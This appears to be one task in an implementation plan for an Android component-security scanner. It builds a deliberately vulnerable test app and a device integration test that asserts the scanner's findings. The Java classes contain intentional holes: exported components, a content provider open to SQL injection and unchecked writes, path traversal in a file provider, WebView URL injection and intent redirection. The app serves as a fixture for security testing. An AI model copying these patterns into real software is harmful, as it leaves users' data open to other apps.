**Interfaces:**
- Consumes: `runner.scan`, `runner.ScanConfig` (Task 12); `find_tool` (Task 5).
- Produces: `testapp/app/build/outputs/apk/debug/app-debug.apk` and a device-marked test asserting exact statuses.

**Prerequisites (manual, once):** `aecs doctor` passes; `sdkmanager "platforms;android-35" "build-tools;35.0.0"`; `brew install gradle`; an AVD from a Google APIs image is running; `testapp/local.properties` contains `sdk.dir=<your ANDROID_HOME>`.

- [ ] **Step 1: Write the integration test**

`tests/test_integration_testapp.py`:
```python
import json
import subprocess
from pathlib import Path

import pytest

from aecs.runner import ScanConfig, scan
from aecs.tools import find_tool

pytestmark = pytest.mark.device
TESTAPP = Path(__file__).resolve().parent.parent / "testapp"
APK = TESTAPP / "app/build/outputs/apk/debug/app-debug.apk"

EXPECTED = {
    ("HiddenActivity", "direct-launch"): "candidate",
    ("ProtectedActivity", "direct-launch"): "requires-privileged",
    ("EchoActivity", "extra-input-reflected"): "confirmed",
    ("WebActivity", "webview-url-injection"): "confirmed",
    ("RedirectActivity", "intent-redirection"): "candidate",
    ("NotesProvider", "provider-read"): "confirmed",
    ("NotesProvider", "provider-sqli"): "confirmed",
    ("NotesProvider", "provider-write"): "confirmed",
    ("SecureProvider", "provider-read"): "requires-privileged",
    ("FilesProvider", "provider-path-traversal"): "confirmed",
    ("WriteReceiver", "receiver-state-change"): "confirmed",
    ("ProtectedReceiver", "receiver-state-change"): "requires-privileged",
    ("SyncService", "service-start"): "confirmed",
    ("BoundService", "service-bind"): "candidate",
}


def test_scan_testapp(tmp_path):
    if find_tool("adb") is None:
        pytest.skip("adb not installed")
    subprocess.run(["./gradlew", "-q", "assembleDebug"], cwd=TESTAPP, check=True)
    run_dir = scan(ScanConfig(apk=APK, out=tmp_path / "out", work=tmp_path / "work", allow_writes=True))
    findings = json.loads((run_dir / "findings.json").read_text())["findings"]
    got = {(f["component"].rsplit(".", 1)[-1], f["check"]): f for f in findings}
    mismatches = {k: (want, got.get(k, {}).get("status")) for k, want in EXPECTED.items()
                  if got.get(k, {}).get("status") != want}
    assert not mismatches, mismatches
    assert any("reachable" in n for n in got[("HiddenActivity", "direct-launch")]["notes"])
```

- [ ] **Step 2: Create the Gradle project**

`testapp/settings.gradle`:
```groovy
pluginManagement {
    repositories { google(); mavenCentral(); gradlePluginPortal() }
}
dependencyResolutionManagement {
    repositories { google(); mavenCentral() }
}
rootProject.name = "aecs-testapp"
include ":app"
```

`testapp/build.gradle`:
```groovy
plugins {
    id 'com.android.application' version '8.7.3' apply false
}
```

`testapp/gradle.properties`:
```
org.gradle.jvmargs=-Xmx2g
```

`testapp/app/build.gradle`:
```groovy
plugins {
    id 'com.android.application'
}

android {
    namespace 'com.aecs.testapp'
    compileSdk 35
    defaultConfig {
        applicationId 'com.aecs.testapp'
        minSdk 24
        targetSdk 35
        versionCode 1
        versionName '1.0'
    }
    compileOptions {
        sourceCompatibility JavaVersion.VERSION_17
        targetCompatibility JavaVersion.VERSION_17
    }
}
```

Run: `cd testapp && gradle wrapper --gradle-version 8.11.1 && cd ..`
Expected: creates `testapp/gradlew`, `testapp/gradlew.bat`, `testapp/gradle/wrapper/*`.

- [ ] **Step 3: Write the manifest**

`testapp/app/src/main/AndroidManifest.xml`:
```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <permission android:name="com.aecs.testapp.permission.INTERNAL"
                android:protectionLevel="signature" />
    <uses-permission android:name="android.permission.INTERNET" />

    <application android:label="aecs testapp">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
        <activity android:name=".HiddenActivity" android:exported="true" />
        <activity android:name=".ProtectedActivity" android:exported="true"
                  android:permission="com.aecs.testapp.permission.INTERNAL" />
        <activity android:name=".EchoActivity" android:exported="true" />
        <activity android:name=".WebActivity" android:exported="true" />
        <activity android:name=".RedirectActivity" android:exported="true" />

        <provider android:name=".NotesProvider" android:authorities="com.aecs.testapp.notes"
                  android:exported="true" />
        <provider android:name=".SecureProvider" android:authorities="com.aecs.testapp.secure"
                  android:exported="true" android:permission="com.aecs.testapp.permission.INTERNAL" />
        <provider android:name=".FilesProvider" android:authorities="com.aecs.testapp.files"
                  android:exported="true" />

        <receiver android:name=".WriteReceiver" android:exported="true">
            <intent-filter><action android:name="com.aecs.testapp.WRITE" /></intent-filter>
        </receiver>
        <receiver android:name=".ProtectedReceiver" android:exported="true"
                  android:permission="com.aecs.testapp.permission.INTERNAL" />

        <service android:name=".SyncService" android:exported="true" />
        <service android:name=".BoundService" android:exported="true" />
    </application>
</manifest>
```

- [ ] **Step 4: Write the Java classes**

All files in `testapp/app/src/main/java/com/aecs/testapp/`.

`MainActivity.java`:
```java
package com.aecs.testapp;

import android.app.Activity;
import android.os.Bundle;
import android.widget.TextView;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getSharedPreferences("session", MODE_PRIVATE).edit().putString("token", "test-token").commit();
        TextView view = new TextView(this);
        view.setText("aecs testapp");
        setContentView(view);
    }
}
```

`HiddenActivity.java`:
```java
package com.aecs.testapp;

import android.app.Activity;
import android.os.Bundle;
import android.widget.TextView;

public class HiddenActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView view = new TextView(this);
        view.setText("hidden screen");
        setContentView(view);
    }
}
```

`ProtectedActivity.java`:
```java
package com.aecs.testapp;

import android.app.Activity;
import android.os.Bundle;
import android.widget.TextView;

public class ProtectedActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView view = new TextView(this);
        view.setText("protected screen");
        setContentView(view);
    }
}
```

`EchoActivity.java`:
```java
package com.aecs.testapp;

import android.app.Activity;
import android.os.Bundle;
import android.util.Log;
import android.widget.TextView;

public class EchoActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        String msg = getIntent().getStringExtra("msg");
        Log.i("EchoActivity", "msg=" + msg);
        TextView view = new TextView(this);
        view.setText(msg);
        setContentView(view);
    }
}
```

`WebActivity.java`:
```java
package com.aecs.testapp;

import android.app.Activity;
import android.os.Bundle;
import android.util.Log;
import android.webkit.WebView;

public class WebActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        WebView webView = new WebView(this);
        setContentView(webView);
        String url = getIntent().getStringExtra("url");
        if (url != null) {
            Log.i("WebActivity", "loading " + url);
            webView.loadUrl(url);
        }
    }
}
```

`RedirectActivity.java`:
```java
package com.aecs.testapp;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;

public class RedirectActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Intent next = getIntent().getParcelableExtra("next");
        if (next != null) {
            startActivity(next);
        }
        finish();
    }
}
```

`NotesProvider.java`:
```java
package com.aecs.testapp;

import android.content.ContentProvider;
import android.content.ContentUris;
import android.content.ContentValues;
import android.content.UriMatcher;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.database.sqlite.SQLiteOpenHelper;
import android.database.sqlite.SQLiteQueryBuilder;
import android.net.Uri;

public class NotesProvider extends ContentProvider {
    private static final UriMatcher MATCHER = new UriMatcher(UriMatcher.NO_MATCH);
    static {
        MATCHER.addURI("com.aecs.testapp.notes", "notes", 1);
    }
    private SQLiteOpenHelper helper;

    @Override
    public boolean onCreate() {
        helper = new SQLiteOpenHelper(getContext(), "notes.db", null, 1) {
            @Override
            public void onCreate(SQLiteDatabase db) {
                db.execSQL("CREATE TABLE notes (_id INTEGER PRIMARY KEY, title TEXT)");
                db.execSQL("INSERT INTO notes (title) VALUES ('first'), ('second')");
            }

            @Override
            public void onUpgrade(SQLiteDatabase db, int oldVersion, int newVersion) {
            }
        };
        return true;
    }

    @Override
    public Cursor query(Uri uri, String[] projection, String selection, String[] args, String sortOrder) {
        SQLiteQueryBuilder qb = new SQLiteQueryBuilder();
        qb.setTables("notes");
        return qb.query(helper.getReadableDatabase(), projection, selection, args, null, null, sortOrder);
    }

    @Override
    public Uri insert(Uri uri, ContentValues values) {
        long id = helper.getWritableDatabase().insert("notes", null, values);
        return ContentUris.withAppendedId(uri, id);
    }

    @Override
    public int update(Uri uri, ContentValues values, String selection, String[] args) {
        return helper.getWritableDatabase().update("notes", values, selection, args);
    }

    @Override
    public int delete(Uri uri, String selection, String[] args) {
        return helper.getWritableDatabase().delete("notes", selection, args);
    }

    @Override
    public String getType(Uri uri) {
        return null;
    }
}
```

`SecureProvider.java`:
```java
package com.aecs.testapp;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.database.Cursor;
import android.net.Uri;

public class SecureProvider extends ContentProvider {
    @Override public boolean onCreate() { return true; }
    @Override public Cursor query(Uri u, String[] p, String s, String[] a, String o) { return null; }
    @Override public Uri insert(Uri u, ContentValues v) { return null; }
    @Override public int update(Uri u, ContentValues v, String s, String[] a) { return 0; }
    @Override public int delete(Uri u, String s, String[] a) { return 0; }
    @Override public String getType(Uri u) { return null; }
}
```

`FilesProvider.java`:
```java
package com.aecs.testapp;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.database.Cursor;
import android.net.Uri;
import android.os.ParcelFileDescriptor;
import java.io.File;
import java.io.FileNotFoundException;

public class FilesProvider extends ContentProvider {
    @Override
    public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
        File file = new File(getContext().getFilesDir(), uri.getLastPathSegment());
        return ParcelFileDescriptor.open(file, ParcelFileDescriptor.MODE_READ_ONLY);
    }

    @Override public boolean onCreate() { return true; }
    @Override public Cursor query(Uri u, String[] p, String s, String[] a, String o) { return null; }
    @Override public Uri insert(Uri u, ContentValues v) { return null; }
    @Override public int update(Uri u, ContentValues v, String s, String[] a) { return 0; }
    @Override public int delete(Uri u, String s, String[] a) { return 0; }
    @Override public String getType(Uri u) { return null; }
}
```

`WriteReceiver.java`:
```java
package com.aecs.testapp;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class WriteReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        context.getSharedPreferences("state", Context.MODE_PRIVATE).edit()
                .putString("value", intent.getStringExtra("value")).commit();
    }
}
```

`ProtectedReceiver.java`:
```java
package com.aecs.testapp;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class ProtectedReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        context.getSharedPreferences("protected", Context.MODE_PRIVATE).edit()
                .putString("value", intent.getStringExtra("value")).commit();
    }
}
```

`SyncService.java`:
```java
package com.aecs.testapp;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;
import java.io.FileOutputStream;
import java.io.IOException;

public class SyncService extends Service {
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try (FileOutputStream out = openFileOutput("sync.txt", MODE_PRIVATE)) {
            out.write(String.valueOf(System.currentTimeMillis()).getBytes());
        } catch (IOException e) {
            Log.e("SyncService", "write failed", e);
        }
        stopSelf(startId);
        return START_NOT_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
```

`BoundService.java`:
```java
package com.aecs.testapp;

import android.app.Service;
import android.content.Intent;
import android.os.Binder;
import android.os.IBinder;

public class BoundService extends Service {
    private final Binder binder = new Binder();

    @Override
    public IBinder onBind(Intent intent) {
        return binder;
    }
}
```

- [ ] **Step 5: Build the app**

Run: `cd testapp && ./gradlew -q assembleDebug && cd .. && ls testapp/app/build/outputs/apk/debug/app-debug.apk`
Expected: the APK path is printed.

- [ ] **Step 6: Check static detection without a device**

Run: `uv run aecs scan testapp/app/build/outputs/apk/debug/app-debug.apk --no-exploit --out /tmp/aecs-static`
Expected: `results: ...`; `findings.md` lists every check key in `EXPECTED`; the three `requires-privileged` rows already have that status.

- [ ] **Step 7: Run the device test against a running Google APIs emulator**

Run: `uv run pytest -m device -v`
Expected: `test_scan_testapp PASSED`. If a status mismatches, the assertion prints `{(component, check): (expected, got)}`; open that finding's `evidence/` directory and `run.log` in the run directory before changing code.

- [ ] **Step 8: Commit**

```bash
git add testapp tests/test_integration_testapp.py
git commit -m "test: deliberately vulnerable test app and device integration test"
```
